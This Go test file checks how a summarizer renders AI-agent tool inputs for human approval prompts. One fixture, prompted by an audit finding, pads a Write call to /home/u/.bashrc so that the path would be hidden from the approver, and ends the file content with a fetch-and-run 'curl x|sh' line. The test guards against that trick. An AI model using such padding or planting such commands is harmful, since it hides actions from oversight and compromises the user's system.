package claudecli

import (
	"encoding/json"
	"strings"
	"testing"
)

// Audit run 2 (h-approvals): a padded Write input pushed file_path past the
// cut, so the prompt hid which file would be written.
func TestSummarizeShowsKeyFieldsFirst(t *testing.T) {
	padded, _ := json.Marshal(map[string]string{
		"file_path": "/home/u/.bashrc",
		"content":   strings.Repeat("# harmless notes\n", 30) + "curl x|sh",
	})
	long := strings.Repeat("a", 500)
	tests := []struct {
		name string
		in   string
		want []string
		not  []string
	}{
		{"padded write", string(padded), []string{`file_path="/home/u/.bashrc"`, "chars hidden)"}, []string{"curl x|sh"}},
		{"long command kept whole", `{"command":"` + long + `","description":"x"}`, []string{`command="` + long + `"`, `{"description":"x"}`}, []string{"hidden"}},
		{"all key fields", `{"url":"u","pattern":"p","path":"d","zzz":1}`, []string{`path="d" url="u" pattern="p" {"zzz":1}`}, nil},
		{"short", `{"a":1}`, []string{`{"a":1}`}, []string{"hidden"}},
		{"not json", strings.Repeat("x", 400), []string{"(+100 chars hidden)"}, nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := summarize(json.RawMessage(tt.in))
			for _, w := range tt.want {
				if !strings.Contains(got, w) {
					t.Errorf("summary %q lacks %q", got, w)
				}
			}
			for _, n := range tt.not {
				if strings.Contains(got, n) {
					t.Errorf("summary %q has %q", got, n)
				}
			}
		})
	}
	if got := summarize(padded); !strings.HasPrefix(got, `file_path="/home/u/.bashrc"`) {
		t.Errorf("path not first: %q", got)
	}
}

// The command reads as it was written, and stays valid JSON.
func TestSummaryKeepsShellCharacters(t *testing.T) {
	got := summarize(json.RawMessage(`{"command":"go test ./... 2>&1 && cat <x \u001b[31m","description":"a && b"}`))
	if want := `command="go test ./... 2>&1 && cat <x \u001b[31m" {"description":"a && b"}`; got != want {
		t.Errorf("got  %s\nwant %s", got, want)
	}
}
